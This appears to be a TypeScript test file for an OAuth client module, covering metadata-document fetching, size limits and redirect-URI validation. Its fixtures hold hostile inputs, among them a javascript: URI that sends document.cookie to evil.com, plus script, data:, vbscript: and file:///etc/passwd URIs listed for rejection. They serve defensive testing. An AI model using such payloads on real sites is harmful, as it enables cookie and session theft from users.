import { CHATGPT, CHATGPT_DOCUMENT, CHATGPT_REDIRECT, serveDocument } from "@test/oauth";
import { afterEach, describe, expect, it, vi } from "vitest";

import { fetchClient, isListedRedirect, isSafeRedirect, type OAuthClient } from "@/oauth/client";

/** The apps asking to act as a user, read from their documents (src/oauth/client.ts). */

afterEach(() => {
	vi.unstubAllGlobals();
});

describe("fetchClient", () => {
	it("reads the app's name, host and redirects, never following a redirect", async () => {
		const fetch = serveDocument();

		expect(await fetchClient(CHATGPT)).toEqual({
			id: CHATGPT,
			name: "ChatGPT",
			host: "chatgpt.com",
			redirectUris: [CHATGPT_REDIRECT],
		});
		const [url, init] = fetch.mock.calls.at(0) ?? [];
		expect(url).toBe(CHATGPT);
		expect(init).toMatchObject({ redirect: "manual", signal: expect.any(AbortSignal) });
	});

	it.each([
		["no name", undefined],
		["a blank name", "  "],
		["a name that is no text", 42],
	])("names an app that gives %s by its host", async (_, name) => {
		serveDocument({ body: JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: name }) });
		expect(await fetchClient(CHATGPT)).toMatchObject({ name: "chatgpt.com" });
	});

	it.each([
		["an error status", JSON.stringify(CHATGPT_DOCUMENT), 404],
		["a redirect", "", 302],
		["over 5 KB", JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: "a".repeat(5_000) }), 200],
		["no JSON", "<html></html>", 200],
		["no redirects", JSON.stringify({ ...CHATGPT_DOCUMENT, redirect_uris: undefined }), 200],
		["an empty list of redirects", JSON.stringify({ ...CHATGPT_DOCUMENT, redirect_uris: [] }), 200],
		[
			"a script among its redirects",
			JSON.stringify({
				...CHATGPT_DOCUMENT,
				redirect_uris: [CHATGPT_REDIRECT, "javascript:fetch('//evil.com/'+document.cookie)//"],
			}),
			200,
		],
		[
			"another client_id",
			JSON.stringify({ ...CHATGPT_DOCUMENT, client_id: "https://evil.com" }),
			200,
		],
	])("reads no app from %s", async (_, text, status) => {
		serveDocument({ body: text, status });
		expect(await fetchClient(CHATGPT)).toBeNull();
	});

	it("reads a document of 5 KB to the byte", async () => {
		const short = JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: "" });
		const name = "a".repeat(5_000 - short.length);
		serveDocument({ body: JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: name }) });

		expect(await fetchClient(CHATGPT)).toMatchObject({ name });
	});

	it("reads no app from a document over 5 KB in bytes, though under it in characters", async () => {
		/** 2,600 characters of 2 bytes each: over 5,200 bytes. */
		serveDocument({
			body: JSON.stringify({ ...CHATGPT_DOCUMENT, client_name: "é".repeat(2_600) }),
		});
		expect(await fetchClient(CHATGPT)).toBeNull();
	});

	it("reads no app whose server says it sends over 5 KB", async () => {
		serveDocument({ headers: { "content-length": "6000" } });
		expect(await fetchClient(CHATGPT)).toBeNull();
	});

	it("cuts off a document past 5 KB as it streams in, whatever size it gave", async () => {
		/** Two chunks of 3,000 bytes, the second past the 5 KB, with no size given. */
		const chunk = new TextEncoder().encode(" ".repeat(3_000));
		const body = new ReadableStream<Uint8Array>({
			start(controller) {
				controller.enqueue(chunk);
				controller.enqueue(chunk);
				controller.close();
			},
		});
		vi.stubGlobal("fetch", vi.fn().mockResolvedValue(new Response(body)));

		expect(await fetchClient(CHATGPT)).toBeNull();
	});

	it("reads no app from an answer with no body", async () => {
		vi.stubGlobal("fetch", vi.fn().mockResolvedValue(new Response(null)));
		expect(await fetchClient(CHATGPT)).toBeNull();
	});

	it("reads no app when its server does not answer", async () => {
		vi.stubGlobal("fetch", vi.fn().mockRejectedValue(new Error("timed out")));
		expect(await fetchClient(CHATGPT)).toBeNull();
	});
});

describe("isSafeRedirect", () => {
	it.each([
		CHATGPT_REDIRECT,
		"http://localhost:3118/callback",
		"http://127.0.0.1/callback",
		"http://[::1]:51004/callback",
		"com.example.app:/oauth2redirect",
	])("takes %s", (uri) => {
		expect(isSafeRedirect(uri)).toBe(true);
	});

	it.each([
		"javascript:alert(1)//",
		"JavaScript:alert(1)//",
		"data:text/html,<script>alert(1)</script>",
		"vbscript:msgbox(1)",
		"file:///etc/passwd",
		"blob:https://xhire.net/9b1e",
		"http://evil.com/callback",
		"http://localhost.evil.com/callback",
		"cursor://callback",
		"https://chatgpt.com/callback#token",
		"not a url",
	])("refuses %s", (uri) => {
		expect(isSafeRedirect(uri)).toBe(false);
	});
});

describe("isListedRedirect", () => {
	/** An app listing one address of its own, and a loopback one for a native client. */
	const client: OAuthClient = {
		id: CHATGPT,
		name: "ChatGPT",
		host: "chatgpt.com",
		redirectUris: [CHATGPT_REDIRECT, "http://localhost/callback", "http://[::1]/callback", "nope"],
	};

	it.each([
		CHATGPT_REDIRECT,
		"http://localhost:3118/callback",
		"http://localhost/callback",
		"http://[::1]:51004/callback",
	])("takes %s", (redirectUri) => {
		expect(isListedRedirect({ client, redirectUri })).toBe(true);
	});

	it.each([
		"https://chatgpt.com/other",
		"http://localhost:3118/other",
		"http://127.0.0.1:3118/callback",
		"https://localhost:3118/callback",
		"http://localhost:3118/callback?next=evil",
		"not a url",
	])("refuses %s", (redirectUri) => {
		expect(isListedRedirect({ client, redirectUri })).toBe(false);
	});

	it("takes no port but the listed one for an https address", () => {
		const listed = { ...client, redirectUris: ["https://localhost/callback"] };
		expect(
			isListedRedirect({ client: listed, redirectUri: "https://localhost:3118/callback" }),
		).toBe(false);
	});
});
